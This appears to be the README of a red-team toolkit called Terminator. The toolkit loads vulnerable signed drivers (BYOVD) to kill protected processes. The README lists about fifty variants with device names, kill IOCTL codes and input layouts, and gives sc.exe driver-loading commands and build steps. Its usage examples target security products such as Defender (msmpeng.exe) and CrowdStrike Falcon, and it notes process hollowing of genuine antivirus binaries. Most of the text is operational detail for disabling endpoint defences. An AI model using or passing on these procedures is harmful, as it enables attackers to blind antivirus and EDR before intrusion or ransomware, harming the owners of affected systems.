# Terminator - Red Team Process Killer

A collection of kernel-mode process termination tools leveraging vulnerable drivers (BYOVD) to kill protected processes from user mode.

## ✅ Verified Working (tested on real hardware, 12.12.2026)

Kill confirmed end-to-end (victim process spawned, killed by the killer's IOCTL,
verified dead). Final verification run: **10/10 PASS** (12.12.2026). Copies of
these killers and their drivers live in the ready-to-use
[`working/`](working/) folder.

| Killer | Driver | Device | Result |
|--------|--------|--------|--------|
| `terminator_kvcore.exe` | `kvcore.sys` (Jiangmin AV, CVE-2026-19193) | `\KvCorePortX0` (filter port) | PASS |
| `terminator_Alinubx.exe` | `Alinubx.sys` (Cruciferra) | `\\.\Alinubx` | PASS |
| `terminator_DCRCVDrv.exe` | `DCRCVDrv.sys` (Cruciferra/MocoMsys) | `\\.\DCRCVDRV_U` | PASS |
| `terminator_eb.exe` | `eb.sys` (rootkit) | `\\.\eb` | PASS |
| `terminator_GoFly64.exe` | `GoFly64.sys` (Nanjing Siyanrui) | `\\.\GoFly` | PASS |
| `terminator_PoisonX.exe` | `PoisonX.sys` (MS HCP, 0day vs CrowdStrike) | `\\.\{F8284233-48F4-4680-ADDD-F8284233}` | PASS |
| `terminator_wsftprm.exe` | `wsftprm.sys` (Warsaw/Topaz, CVE-2023-52271) | `\\.\Warsaw_PM` | PASS |
| `terminator_NSecKrnl.exe` | `NSecKrnl.sys` (ValleyRAT, CVE-2025-68947) | `\\.\NSecKrnl`, IOCTL `0x2248E0` (QWORD PID; driver always returns `STATUS_UNSUCCESSFUL` — Error 31 in the log is normal, the kill happens) | PASS ×2 |
| `terminator_ZYArKit.exe` | `ZYArKit.sys` (V-secure 2.0) | `\\.\ZyArk`, IOCTL `0x22CEF0` (2108 B buffer) | PASS ×2 |
| `terminator_Truesight.exe` | `Truesight.sys` (Adlice/Check Point RogueKiller) | `\\.\TrueSight`, IOCTL `0x22E044` (DWORD PID; RE: third `cmp`-branch of the dispatcher → runtime-resolved `ZwTerminateProcess`) | PASS ×2 |

Quick start (admin):

```bat
cd "D:\Offensive  tool'kit\RED TEAM TOOLS\Malware\Terminator\working"
start victim.exe
sc.exe create kvcore type= kernel start= demand binPath= "<abs path to working\kvcore.sys>"
sc.exe start kvcore
terminator_kvcore.exe -proc victim.exe
sc.exe stop kvcore & sc.exe delete kvcore
```

Known BSOD-risk drivers (test in a VM / with a snapshot first):
`GGProtect64`, `viragt64`, `dkrtk`, `ktapi`, `throttlestop`, `BurntCigar`, `abyssworker`.

## Project Structure

```
Terminator/
├── src/                     # C++ sources – one file per driver variant (51 files)
│   ├── terminator.hpp       # Shared class interface
│   └── terminator_<Variant>.cpp   (Terminator_libwasys.cpp – historical name)
├── driver/                  # Vulnerable drivers (48 .sys + wbmf_module.dll)
├── working/                 # Verified-working killers + their drivers (see above)
├── unchecked_drivers/       # Extra LOLDrivers samples without a confirmed
│                            #   kill primitive yet (not committed, see SKIPPED.md)
├── dist/                    # Compiled executables (build output, git-ignored)
├── tools/                   # drvre.js – offline driver RE checker: PE/imports,
│   │                        #   device/port guess, kill-primitive scoring, exact
│   │                        #   dispatch tables (sub-base + cmp chains),
│   │                        #   runtime-resolved kill sinks, packer detection,
│   │                        #   JSON export (--json / --batch)
├── tests/                   # test.ps1 – automated harness (sc create/start,
│   │                        #   victim.exe, PASS/FAIL per variant, results.csv)
│   ├── victim.cpp/.exe      # dedicated test victim (no windows, no shims)
│   └── devprobe.c/.exe      # device discovery: -check / -probe (lazy devices)
├── SKIPPED.md               # Drivers rejected with reasons
├── build.ps1                # Build script for all 51 variants
├── LICENSE
└── README.md
```

## Compilation

Requires MinGW-w64 (GCC) on Windows.

### Build everything

```powershell
powershell -ExecutionPolicy Bypass -File build.ps1
```

### Build a single variant

```powershell
powershell -ExecutionPolicy Bypass -File build.ps1 -Variant DCRCVDrv
```

### Manual build

```powershell
g++ --% src\<variant>.cpp -o dist\terminator_<Variant>.exe -Oz -ffunction-sections -fdata-sections -static -static-libgcc -static-libstdc++ -Wl,--gc-sections -W
```

Flags breakdown:

| Flag | Purpose |
|------|---------|
| `--%` | PowerShell stop-parsing token (passes args literally to g++) |
| `-Oz` | Optimize for minimum size |
| `-ffunction-sections` / `-fdata-sections` | Place each function/data in separate section |
| `-static` / `-static-libgcc` / `-static-libstdc++` | Static linking (no runtime DLL dependencies) |
| `-Wl,--gc-sections` | Linker garbage-collects unused sections |
| `-W` | Enable warnings |

Output: standalone static executables in `dist/`.

## Technical Focus

All variants share a common architecture:
- Enumerate running processes via `CreateToolhelp32Snapshot()`
- Case-insensitively match target process names
- Continuously monitor for target processes (300 ms interval)
- Send kernel-mode termination IOCTLs to the vulnerable driver

### Variants

| Variant | Executable | Driver Device | IOCTL | Input | Notes |
|---------|------------|---------------|-------|-------|-------|
| STProcessMonitorDriver | `dist\terminator_STProcessMonitorDriver.exe` | `\\.\STProcessMonitorDriver` | `0xB822200C` | 8 bytes (ULONG64 PID) | CVE-2026-0828 related |
| libwasys | `dist\terminator_libwasys.exe` | `\\.\WasysControl` | `0x22E00C` | 4 bytes (DWORD PID) | Direct IOCTL |
| MonProcessControl | `dist\terminator_MonProcessControl.exe` | `\\.\MonProcessControl` | `0x0022400C` | 4 bytes (DWORD PID) | Requires relocation to `C:\HONOR\MagicAnimation\MagicSpaceTurbo.exe` due to path check |
| DCRCVDrv | `dist\terminator_DCRCVDrv.exe` | `\\.\DCRCVDRV_U` | `0x2205C0` | 4 bytes (DWORD PID) | Cruciferra BYOVD driver (MocoMsys), input length check is `>= 4` |
| Alinubx | `dist\terminator_Alinubx.exe` | `\\.\Alinubx` | `0x222024` | 8 bytes (DWORD PID + DWORD exit status) | Cruciferra BYOVD driver (CnCrypt), exit status `0` = normal termination path |
| wsftprm | `dist\terminator_wsftprm.exe` | `\\.\Warsaw_PM` | `0x22201C` | 1036 bytes (PID as DWORD in first 4 bytes) | Warsaw / Topaz OFD, CVE-2023-52271, not on MS blocklist |
| viragt64 | `dist\terminator_viragt64.exe` | `\\.\viragtlt` | `0x82730030` | 500 bytes (process **name**) | Kills by process name, not by PID |
| GoFly64 | `dist\terminator_GoFly64.exe` | `\\.\GoFly` | `0x12227A` | 4 bytes (DWORD PID) | WFP network filter (Nanjing Siyanrui), also abused in the wild |
| eb | `dist\terminator_eb.exe` | `\\.\eb` | `0x222024` | 4 bytes (DWORD PID) | eb.sys rootkit driver, research by @j3h4ck |
| PoisonX | `dist\terminator_PoisonX.exe` | `\\.\{F8284233-48F4-4680-ADDD-F8284233}` | `0x22E010` | ASCII decimal PID string | Microsoft HCP signed (2025), 0day used against CrowdStrike Falcon |
| --- LOLDrivers kill-PoC batch (41) --- | | | | | |
| CcProtect | `dist\terminator_CcProtect.exe` | `\\.\CcProtect` | `0x222024` | 4 bytes (DWORD PID) | CnCrypt CcProtect, PoC: BlackSnufkin/CcProtect-Killer |
| EnPortv | `dist\terminator_EnPortv.exe` | `\\.\EnPortv` | `0x223078` | 16 bytes `{selfPID, targetPID}` | EnCase Forensic (KOSEC/BlackSnufkin), admin |
| GGProtect64 | `dist\terminator_GGProtect64.exe` | `\\.\GGProtect64` | `0x223C04` | 4 bytes (DWORD PID) | init: register `0x223C14` with `selfPID ^ 0x5A84`; PoC: Haider303/GGProtect-exploit |
| GameDriverX64 | `dist\terminator_GameDriverX64.exe` | `\\.\HtAntiCheatDriver` | `0x222040` | 8 bytes `{magic 0xFA123456, PID}` | CVE-2025-61155; auth = process must load DLLs named QmGUI4.dll/QmGUI.dll/gameuirender.dll (tool copies+loads them) |
| NSecKrnl | `dist\terminator_NSecKrnl.exe` | `\\.\NSecKrnl` | `0x2248E0` | 8 bytes (QWORD PID) | CVE-2025-68947 (ValleyRAT), tool enables SeDebugPrivilege |
| PCTcore64 | `dist\terminator_PCTcore64.exe` | `\\.\PCTCoreDriver` | `0x80008644` | 16 bytes `{PID, exitCode}` | CVE-2026-8501 (PC Tools), PoC: BlackSnufkin/PCTcore64-Killer |
| ProcessCtr | `dist\terminator_ProcessCtr.exe` | `\\.\ProcessCtr` | `0x89DB202C` | 4 bytes (DWORD PID) | EsafeNet, PoC: The-Sword-of-Constantine/UsingBYOVD |
| ZYArKit | `dist\terminator_ZYArKit.exe` | `\\.\ZyArk` | `0x22CEF0` | 2108 bytes, process handle @2096, exitCode @2100 | V-secure 2.0 (KOSEC), OpenProcess first |
| BootRepair | `dist\terminator_BootRepair.exe` | `\\.\BootRepair` | `0x222014` | 4 bytes (DWORD PID) | Lenovo PC Manager "Phantom Killer" (redteamfortress/PhantomKiller), kills PPL |
| ardrv | `dist\terminator_ardrv.exe` | `\\.\ardrv` | `0x2420031` | 4 bytes (DWORD PID) | OPSWAT AppRemover, CVE-2026-36425, kills PPL |
| Truesight | `dist\terminator_Truesight.exe` | `\\.\TrueSight` | `0x22E044` | 4 bytes (DWORD PID) | Adlice/Check Point RogueKiller, PoC: ph4nt0mbyt3/Darkside |
| Ollama | `dist\terminator_Ollama.exe` | `\\.\Ollama` | `0x222000` | 4 bytes (DWORD PID) | RONINGLOADER (Elastic); **driver sample must be downloaded from VirusTotal** (404 in LOLDrivers) |
| BurntCigar | `dist\terminator_BurntCigar.exe` | `\\.\KApcHelperLink1` | `0x222094` | ASCII process name | Sophos BurntCigar; **kills by name**; device name may differ per build |
| abyssworker | `dist\terminator_abyssworker.exe` | `\\.\fqg0Et4KlNt4t4s1JT` | `0x222144` | 4 bytes (DWORD PID) | MEDUSA/ABYSSWORKER (Elastic); init: password `0x222080` + API load `0x2220c0`; device name per-build |
| dkrtk | `dist\terminator_dkrtk.exe` | `\\.\keHeperDriverLink` | `0x222094` | 4 bytes (DWORD PID) | BlackCat/Ktgn (Trend Micro); init: activate `0x222088` (0x42-byte array); device name per-build |
| pxscan | `dist\terminator_pxscan.exe` | `\\.\pxscan` | `0x22E044` | NULL input | CVE-2025-60349 (Prevx); target via registry `...\Services\pxscan\Files`, kill ~10 s delayed |
| SysDiag | `dist\terminator_SysDiag.exe` | `\\.\SysDiag::IOKit` (fallback `\\.\HR::ActMon`) | `0x2200b8` | 16 bytes `{PID, status}` in/out | Huorong 6.0 BYOTC (xusheng6 gist); genuine SysDiag.exe recommended |
| AToolsKrnl64 | `dist\terminator_AToolsKrnl64.exe` | `\\.\Global\AToolsKrnl` (fallback `\\.\AToolsKrnl`) | `0x99000050` | 4 bytes (DWORD PID) | Antiy ATool BYOTC (xusheng6 gist); genuine AToolWTL.exe recommended |
| RCFlCtrl | `dist\terminator_RCFlCtrl.exe` | `\\.\RCFlCtrl` | `0x85000158` | 8 bytes (QWORD PID) | RedCastle; medium confidence (magdyalaqil RE PoC) |
| ADRMDRVSYS | `dist\terminator_ADRMDRVSYS.exe` | `\\.\ADRMDRVSYS` (fallback `\\.\Warsaw_PM`) | `0x22201C` | 1036 bytes, u64 PID @0, in/out | ADLINK (blackout-reloaded PoC); device name measured on-target |
| BdApiUtil | `dist\terminator_BdApiUtil.exe` | `\\.\BdApiUtil` | `0x800024B4` | 4 bytes (DWORD PID) | Baidu Antivirus (RainbowDynamix/GoodBaiii, LOLDrivers #231) |
| HwOs2Ec | `dist\terminator_HwOs2Ec.exe` | `\\.\HwOs2EcX64` | `0x22400C` | 4 bytes (DWORD PID) | Huawei (LOLDrivers #409); device extracted from sample; rejects PID 0/4 |
| xkpsm | `dist\terminator_xkpsm.exe` | `\\.\xkpsm` | `0x8505E008` | 8 bytes (PID as CLIENT_ID) | xkeeper (LOLDrivers #343); exit code 0xC0000001 |
| kgameprotect | `dist\terminator_kgameprotect.exe` | `\\.\kgameprotect` | `0x222048` | 4 bytes (DWORD PID) | kgameprotect, FILE_ANY_ACCESS (LOLDrivers PR #428) |
| ccekrnl | `dist\terminator_ccekrnl.exe` | `\\.\CCEKrnl` | `0x22E01F` | 24 bytes `{PID, access, HANDLE*}` broker | Comodo CCEKrnl: driver opens the process, usermode `TerminateProcess(h, 0x434345)` |
| DsArk64 | `dist\terminator_DsArk64.exe` | `\\.\DsArk` | `0x80863008` | 4 bytes (DWORD PID) | 360 Total Security; tool sets `HKLM\SYSTEM\CCS\Services\360FsFlt\daboot=1`; BYOTC — hollow genuine 360Sys |
| fortimon3 | `dist\terminator_fortimon3.exe` | `\Fortimon3FilterAntiExploitPort` (filter port) | `FilterSendMessage` | 8 bytes `{0x6C6C696B, PID}` | FortiClient anti-exploit, CVE-2026-84386 (mein-0/FortiMon_PPL), admin |
| probmon | `dist\terminator_probmon.exe` | `\ITM_Mon` (filter port) | `FilterSendMessage` x2 | 8 B `{3, PID}` then 12 B `{1, 1, selfPID}` | ESET Embargo ransomware CVE-2024-26506 (gavz/s4killer); minifilter registry + FilterLoad required |
| kvcore | `dist\terminator_kvcore.exe` | `\KvCorePortX0` (filter port) | `FilterSendMessage` | 104 bytes, cmd 0x1D, PID @0x18 | Jiangmin AV, CVE-2026-19193 (patrickt2017) |
| usafe | `dist\terminator_usafe.exe` | `\{39341D19-B97D-4969-ADCE-4C7E934FDF49}` (ALPC) | `FilterSendMessage` | AES-256-ECB/PKCS7 12->16 B `{0x757B, PID, 0}` | CVE-2026-142711 (Element2023H); handshake + activate first |
| NeacSafe64 | `dist\terminator_NeacSafe64.exe` | `\OWNeacSafePort` (per-title ports) | `FilterSendMessage` | 40 B connect ctx `{0x4655434B, ver, key[32]}`; kill op 20, 16 B SSE-encoded | NetEase, CVE-2025-45737, **PPL-kill** (hax0r31337/za233) |
| 360Box64 | `dist\terminator_360Box64.exe` | `\Safe360BoxPort` (filter port) | `FilterSendMessage` | msg 0x13 (24 B, PID, group 0x42594F54) -> 0x31 (16 B) | 360 BYOTC (xusheng6 gist); caller must be genuine QHSafeMain.exe; **360Box64_win10.sys sample missing (404), 360FsFlt included** |
| mbamchameleon | `dist\terminator_mbamchameleon.exe` | `\\.\mbamchameleon` | `0x222008` -> `0x222024` | register (NULL) then DWORD PID | Malwarebytes 3.2 BYOTC (LOLDrivers #435); caller must be genuine MBAM.exe (hollowing) |
| xhunter1 | `dist\terminator_xhunter1.exe` | `\\.\xhunter` (fallback `\\.\xhunter1`) | `WriteFile` cmd 800 | 624 B request (magic 0x345821AB, xor 0x41414141) | XIGNCODE3 (BlackSnufkin AxHunter); handle-stomp kill vs all victim handles; PPL via cmd 785 |
| xhunter2 | `dist\terminator_xhunter2.exe` | `\Device\xhunter2` (NtCreateFile + EA WBCT) | `WriteFile` 1184 B LCG-XOR frame | cmds 777->779->775->785->791->800 | XIGNCODE3 v2; **needs `wbmf_module.dll` next to the exe** (in `driver/`) |
| KfeCo10X64 | `dist\terminator_KfeCo10X64.exe` | COM `KillerNetworkService` | `CoCreateInstance {7972960B-...}` | **argument = service name** (stop+disable via IGroupBoostManager) | Intel Killer NIC (zwclose/KillerVuln2), unpriv |
| KfeCo11X64 | `dist\terminator_KfeCo11X64.exe` | COM `KillerNetworkService` | same as KfeCo10 | same as KfeCo10 | newer build, same COM mechanism |
| ktapi | `dist\terminator_ktapi.exe` | `\\.\ktapi` | `0x82007000` phys-map + EPROCESS patch | MAP_PHYSICAL_INPUT struct | The Gentlemen (Expel + n00bDebugger-git/ktapi-exploit-PoC); offsets for build 19045 |
| throttlestop | `dist\terminator_throttlestop.exe` | `\<service name>` | `0x80006498/9C` phys R/W | EPROCESS patch in physical memory | TechPowerUp, CVE-2025-7771; **argument = service name** (device = service name) |
| poortry | `dist\terminator_poortry.exe` | `\\.\KApcHelper1` | handshake `0x222088` -> kill `0x222094` | 4 bytes (masked PID) | POORTRY/STONESTOP (Mandiant/SentinelOne); sentinel DWORD is a per-build loader constant (placeholder) |
| rspot | `dist\terminator_rspot.exe` | `\UkComPort_rs_rspot-<0..9>` (filter port) | `FilterSendMessage` | 32 B `{0, 0, 8, 0x224068, PID, pad}` | Beijing Rising (ESET "VulnDriver.Rising.A"); fully RE'd from sample, medium confidence (port message path) |

### Driver Hashes (SHA256)

### Driver Hashes (SHA256 + MD5)

| Driver | SHA256 | MD5 | Size |
|--------|--------|-----|------|
| `360FsFlt_win10.sys` | `1c738be5e36be196c23c0d092ed1dd2e81b00158475e0f361105e0cdc9726d0c` | `3e85c7fef77b908bead77d205596921d` | 564 KB |
| `4.sys` | `8e035beb02a411f8a9e92d4cf184ad34f52bbd0a81a50c222cdd4706e4e45104` | `6fcf56f6ca3210ec397e55f727353c4a` | 2615 KB |
| `ADRMDRVSYS.sys` | `9822ecd5b19022c6db17a0c2bf4a26c00216b456a834371e11ba20323efa7262` | `ca6367efbebda8123aa7bdaa8f38dff7` | 26 KB |
| `AToolsKrnl64.sys` | `f85af685660a28e3cd18e2c9ef6b1fbb440ae0c5934e625e8a055e1f158c3e56` | `f0a5d14e0a8acea507ef9a694661e544` | 700 KB |
| `Alinubx.sys` | `611b3ba687b7f46319a19609605ddfe5225e6d85277d8e923eea3fdb6f7b5b61` | `10b3049f4a954665512eca5d24728c89` | 526 KB |
| `BdApiUtil.sys` | `d8ce0a5866178495a66d23c9587822164966111fcd34764011e907951c599711` | `6d46f925df569b488e9b63778ab0d91e` | 153 KB |
| `CCEKrnl.sys` | `bf0c3dde6b66a1ee7a43f7d9efef2a22334ad727bee2d4a72d7a8e82d3a781e5` | `d42b6b79e30f1184728675137652b022` | 168 KB |
| `CcProtect.sys` | `5f0cfe8357bb52b45068ddbac053e32bc38e6cb5e086746f5402657b0a5cfb1c` | `e74d70c851e0c39cdb19af3bd2920efd` | 482 KB |
| `DCRCVDrv.sys` | `87e8d39db624f37d3e77aedf487a2dfd197f71a4730ea74f4e7a4341deaec2ff` | `567c158ee0858f8e941d4ab7a6c18dbc` | 138 KB |
| `DsArk64.sys` | `86127dbc92e2896319d1c9117b85e6db01ff001f3a85614d5ef9088d181b044a` | `5c586f9912585f5f3138b12b4f8d38e4` | 177 KB |
| `EnPortv.sys` | `d42f1b420747b82533e33107c710c45c29ff20aa5da3d1c8498b7bed7f9ebc81` | `20a783d3d7076d7a51c66e9eac2ae643` | 73 KB |
| `GGProtect64.sys` | `0aa69aee93c6be9bc82680a7df99c114591038ae02e6666fc6e42acb09643111` | `b6a0d03122bd968b40ce97c145b491c7` | 164 KB |
| `GameDriverX64.sys` | `9ddae47ff968343a8c32a5344060257fdc08e2a7bdb9a227c8b3a584ee3c9f1e` | `8f0577d28c4ff5f71b149f444bfaba8e` | 56 KB |
| `GoFly64.sys` | `2fdfdd13a0c548bb68c9d5aa8599a9265d4659da3e237fe7a42ac6ac06b9a06a` | `26b2da88cb95b98b46bb985f67f76154` | 129 KB |
| `HwOs2Ec10x64.sys` | `c4e93449453cf67c5d5605bb8f425207a738a242fdb432d720acc32faa74926c` | `63bfd6567f4c704e8ed6530f5cdd704e` | 57 KB |
| `KfeCo10X64.sys` | `b583414fcee280128788f7b39451c511376fe821f455d4f3702795e96d560704` | `697f698b59f32f66cd8166e43a5c49c7` | 180 KB |
| `KfeCo11X64.sys` | `9a91d6e83b8fdec536580f6617f10dfc64eedf14ead29a6a644eb154426622ba` | `c901887f28bbb55a10eb934755b47227` | 181 KB |
| `MonProcessControl.sys` | `6972a74a659063b40687dd10ccc52451507b0b5ebb1e2d6251797d1f50390a7c` | `91c293a139a25a858876f58bf94299ea` | 66 KB |
| `NSecKrnl.sys` | `206f27ae820783b7755bca89f83a0fe096dbb510018dd65b63fc80bd20c03261` | `80961850786d6531f075b8a6f9a756ad` | 24 KB |
| `NeacSafe64.sys` | `1d828fe7d97620cd92275c6d14fe9721c9b04b514f4dce084f7f6ea05b7d5acd` | `1607f41c32e67edf39d0968f332aef9f` | 18281 KB |
| `PCTcore64.sys` | `c76dd87891e3e30db2aed057e7b04c19ca264f434c21f68a7a2d9b17a97aff39` | `60f19af0a9a26851ad9bc2d981afbac6` | 228 KB |
| `PoisonX.sys` | `a5035cbd6c31616288aa66d98e5a25441ee38651fb5f330676319f921bb816a4` | `2cc835399634d1f8f50e465201bfd877` | 19 KB |
| `ProcessCtr.sys` | `d64eeb940daffdc8327fb18b160c20e539088cf8407813655f59efa9fdf0022e` | `5ee52684ee22f3ad730b6af7e327d82b` | 43 KB |
| `ProcessMonitorDriver.sys` | `48b70203fd265d135704d84ac8406774d95bb424ce5b41c41db65672e6bbb1ca` | `e87cdb13a25d448f96fe017d7871c71a` | 43 KB |
| `RCFlCtrl.sys` | `04bdcd0c70fb07e1c551be3078cf0e82cf53dd4dba3752b74e5db4a715933d16` | `e53dd75097a7afbb9bdf68713d47df01` | 105 KB |
| `ZYArKit.sys` | `46883bc25c77678f60c1b836f4c438d87158c9af6b229f533522f635a0d5276e` | `d751a1ebc49ecd3ce75ef683878057db` | 91 KB |
| `ardrv.sys` | `7504887e1e195ad585cffa5b6a5034161a7cc49f351123d60def79302bdb8326` | `567f0e5ba3865b0c3af7083ca02794d9` | 17 KB |
| `bootrepair.sys` | `5ab36c116767eaae53a466fbc2dae7cfd608ed77721f65e83312037fbd57c946` | `82699276b0f59a2304120a6baaf64a6b` | 30 KB |
| `dkrTK.sys` | `52d5c35325ce701516f8b04380c9fbdb78ec6bcc13b444f758fdb03d545b0677` | `a837302307dace2a00d07202b661bce2` | 2388 KB |
| `eb.sys` | `97bd65e98cdc4e93d49edd4ea905d43a61244df0fd3323e6649330de3b1be091` | `4e5136230ec590ce6ef038aac6e72cb2` | 49 KB |
| `fortimon3.sys` | `6f131b58dfe47cb7fc721f1023e55242a6f2043fa337467338844fdf338f010f` | `e2b86d1430fbb4cdc6d88ad929713d7a` | 93 KB |
| `ilbwasys.sys` | `9ab46d69339ad7d388f8e49b4fea0171f18ccb9c6ab68129129859405fd8e961` | `8ada5b2753c26c16bab5f27a7044f2bf` | 54 KB |
| `isodrivep64.sys` | `1e42c8cb410a7ed653cfe62bbd8cf191f31a47337fe1ffcc35232d03f2da05ef` | `9085c848e3b632fdc01cf64d95d3e0fc` | 2159 KB |
| `kgameprotect.sys` | `6c1d596d18213e24f0c88d58ea7f3ca24114eded806b6198a8abc701251126ee` | `cb1f1880aafd7d9bbdd70c54e56c9dd0` | 58 KB |
| `ktapi.sys` | `9ca9432b0d29204cb5420a1a6b01533d4552130c2a8a5ecd7837efadefb4a046` | `2c10be1aea72b7bdf07c735a4ad68876` | 14 KB |
| `kvcore.sys` | `ae4abb650c7df1d3654afc814617de6f6589dc2c3be434154b3be0f6521e2259` | `109cdc24ccd4872a3e4bf6f2d4f3c3d4` | 180 KB |
| `mJj0ge.sys` | `5f6fec8f7890d032461b127332759c88a1b7360aa10c6bd38482572f59d2ba8b` | `3d0b3e19262099ade884b75ba86ca7e8` | 2643 KB |
| `mbamchameleon.sys` | `d86b9b20788b6bff70a1a4c4111b2ea33b9ec705cc6b8fe869362fc3899820a3` | `1258a8e1beab105aa96c93aa34dd9ef8` | 229 KB |
| `probmon.sys` | `023d722cbbdd04e3db77de7e6e3cfeabcef21ba5b2f04c3f3a33691801dd45eb` | `8c8c93a6b6c6d6e632a54877fc1a209e` | 30 KB |
| `pxscan.sys` | `b854c4c2c860b8cf00808ba07b9ebbfff66d483b8a2aa15a94211e57b84ee1f2` | `66d4d00c8908888a68b749d91f1e6789` | 36 KB |
| `rspot.sys` | `ea8c8f834523886b07d87e85e24f124391d69a738814a0f7c31132b6b712ed65` | `054a32d6033b1744dca7f49b2e466ea2` | 82 KB |
| `sysdiag.sys` | `5aeae04dd27ff148cb8c0f646e34b0404a963b8ec6fc930e75ae5b09d5ec3291` | `1b2497558f05c560e25b09c45d033245` | 546 KB |
| `throttlestop.sys` | `16f83f056177c4ec24c7e99d01ca9d9d6713bd0497eeedb777a3ffefa99c97f0` | `6bc8e3505d9f51368ddf323acb6abc49` | 49 KB |
| `truesight.sys` | `bfc2ef3b404294fe2fa05a8b71c7f786b58519175b7202a69fe30f45e607ff1c` | `f53fa44c7b591a2be105344790543369` | 52 KB |
| `usafe.sys` | `0ee3805b8a4ddc33d019c8be73b62214a15e74df031a462ee703bcdcb6eead79` | `b709bf7d644f97deb1ac5ef0ce7f4150` | 69 KB |
| `viragt64.sys` | `58a74dceb2022cd8a358b92acd1b48a5e01c524c3b0195d7033e4bd55eff4495` | `43830326cd5fae66f5508e27cbec39a0` | 81 KB |
| `wbmf_module.dll` | `aaf7153ea72e48b676a8e72b3068a027ac7abc153c0ff28840a95d0f0c0f47c6` | `b172095be56a4f145f83392ec884bbac` | 176 KB |
| `wsftprm.sys` | `ff5dbdcf6d7ae5d97b6f3ef412df0b977ba4a844c45b30ca78c0eeb2653d69a8` | `2f4b5a0d98bc4e5616f2dd04337ae674` | 38 KB |
| `xkpsm.sys` | `28c5bb735f9fc38e0ebd366978898f0cfcd455e4ff8bf1a321768b09e01ee84d` | `bb08ca77afc108421b8135d22ea6b374` | 15 KB |

### Code Analysis

**`Terminator::GetProcessPids()`**
- Creates a snapshot via `CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS)`
- Iterates all processes with `Process32First`/`Process32Next`
- Case-insensitive match against target process names
- Returns vector of matching PIDs

**`Terminator::ProcessKill()`**
- Opens a handle to the vulnerable driver device
- Enters an infinite monitoring loop (300 ms interval)
- For each discovered PID, sends the variant's kill IOCTL
- Logs only on kill attempts

**`Relocate()` (MonProcessControl only)**
- Copies the executable to `C:\HONOR\MagicAnimation\MagicSpaceTurbo.exe`
- Relaunches from there to bypass the driver's path validation
- Cleans up after execution

## Usage Guide

### Prerequisites

Load the appropriate vulnerable driver (requires Administrator). General pattern:

```cmd
sc.exe create <ServiceName> type=kernel binPath="C:\Path\To\Terminator\driver\<DriverFile>.sys"
sc.exe start <ServiceName>
```

The `<ServiceName>` does not matter for most drivers (the device/symlink is fixed
by the driver code), but the `binPath` must point at the matching `.sys` from `driver/`.

Special cases:

| Variant | Special requirement |
|---------|---------------------|
| `throttlestop` | service name = device name; run the tool with `-proc <ServiceName>` |
| `KfeCo10X64` / `KfeCo11X64` | argument = **service names** to stop (not process names); driver can stay unloaded (COM works after first load) |
| `probmon` | minifilter: add registry `HKLM\SYSTEM\CurrentControlSet\Services\probmon\Instances\probmon Instance` (`Altitude=145610`, `DefaultInstance`), then load via `fltmc filters` / FilterLoad |
| `360Box64` | minifilter 360FsFlt; BYOTC — must be called from a genuine `QHSafeMain.exe` image (hollowing) |
| `DsArk64` | tool sets `HKLM\SYSTEM\CCS\Services\360FsFlt\daboot=1` itself; BYOTC via genuine 360Sys |
| `SysDiag` / `AToolsKrnl64` | BYOTC — genuine `SysDiag.exe` / `AToolWTL.exe` recommended |
| `mbamchameleon` | BYOTC — caller must be genuine `MBAM.exe` (3.2.0.456) via hollowing |
| `GameDriverX64` | tool copies+loads `QmGUI4.dll`/`QmGUI.dll`/`gameuirender.dll` next to itself (auth check) |
| `xhunter2` | `wbmf_module.dll` (in `driver/`) must sit next to the exe |
| `Ollama` | `ollama.sys` sample is **not in `driver/`** — download from VirusTotal (sha256 `2515b546...`, see SKIPPED.md) |
| `pxscan` | kill is delayed (~10 s) via registry `...\Services\pxscan\Files` |
| `MonProcessControl` | tool relocates itself to `C:\HONOR\MagicAnimation\MagicSpaceTurbo.exe` |

Example (original ten):

```cmd
sc.exe create STProcessMonitorDriver type=kernel binPath=C:\Path\To\Terminator\driver\ProcessMonitorDriver.sys
sc.exe start STProcessMonitorDriver

:: libwasys
sc.exe create WasysControl type=kernel binPath=C:\Path\To\Terminator\driver\ilbwasys.sys
sc.exe start WasysControl

:: MonProcessControl
sc.exe create MonProcessControl type=kernel binPath=C:\Path\To\Terminator\driver\MonProcessControl.sys
sc.exe start MonProcessControl

:: DCRCVDrv
sc.exe create dcrc type=kernel binPath=C:\Path\To\Terminator\driver\DCRCVDrv.sys
sc.exe start dcrc

:: Alinubx
sc.exe create alinbx type=kernel binPath=C:\Path\To\Terminator\driver\Alinubx.sys
sc.exe start alinbx

:: wsftprm
sc.exe create wsftprm type=kernel binPath=C:\Path\To\Terminator\driver\wsftprm.sys
sc.exe start wsftprm

:: viragt64
sc.exe create viragt64 type=kernel binPath=C:\Path\To\Terminator\driver\viragt64.sys
sc.exe start viragt64

:: GoFly64
sc.exe create GoFly64 type=kernel binPath=C:\Path\To\Terminator\driver\GoFly64.sys
sc.exe start GoFly64

:: eb
sc.exe create eb type=kernel binPath=C:\Path\To\Terminator\driver\eb.sys
sc.exe start eb

:: PoisonX
sc.exe create PoisonX type=kernel binPath=C:\Path\To\Terminator\driver\PoisonX.sys
sc.exe start PoisonX
```

### Run Terminator

All variants use the same syntax:

```cmd
<terminator_exe> -proc <process_name1> [process_name2] ...
```

Examples:

```cmd
dist\terminator_STProcessMonitorDriver.exe -proc notepad.exe
dist\terminator_libwasys.exe -proc msmpeng.exe csrss.exe
dist\terminator_MonProcessControl.exe -proc antivirus.exe
dist\terminator_DCRCVDrv.exe -proc msmpeng.exe
dist\terminator_Alinubx.exe -proc msmpeng.exe csrss.exe
dist\terminator_wsftprm.exe -proc msmpeng.exe avp.exe
dist\terminator_viragt64.exe -proc csrss.exe
dist\terminator_GoFly64.exe -proc MsMpEng.exe NisSrv.exe
dist\terminator_eb.exe -proc CSFalconService.exe
dist\terminator_PoisonX.exe -proc MSASCui.exe
```

### Output

```
[+] Connected to driver. Monitoring for processes...
[*] Sending IOCTL 0xB822200C to terminate PID 4188...
[+] Success! IOCTL sent for PID 4188.
```

For MonProcessControl, relocation messages appear first if not already in the expected path.

## Finding the Kill IOCTL (drvre methodology)

For a driver `D`, a candidate control code `c` is vulnerable iff all three
predicates hold:

```
vulnerable(c) = openable(DACL) ∧ dispatched(c) ∧ reachesSink(c)
```

- **openable(DACL)** — the device can be opened from user mode. Empirical
  gate: `devprobe.exe -check <name>` (the kernel performs the ACE check for
  us). Statically visible only when the SD string is hardcoded (rare for AV).
- **dispatched(c)** — `c` belongs to the driver's dispatch namespace: either
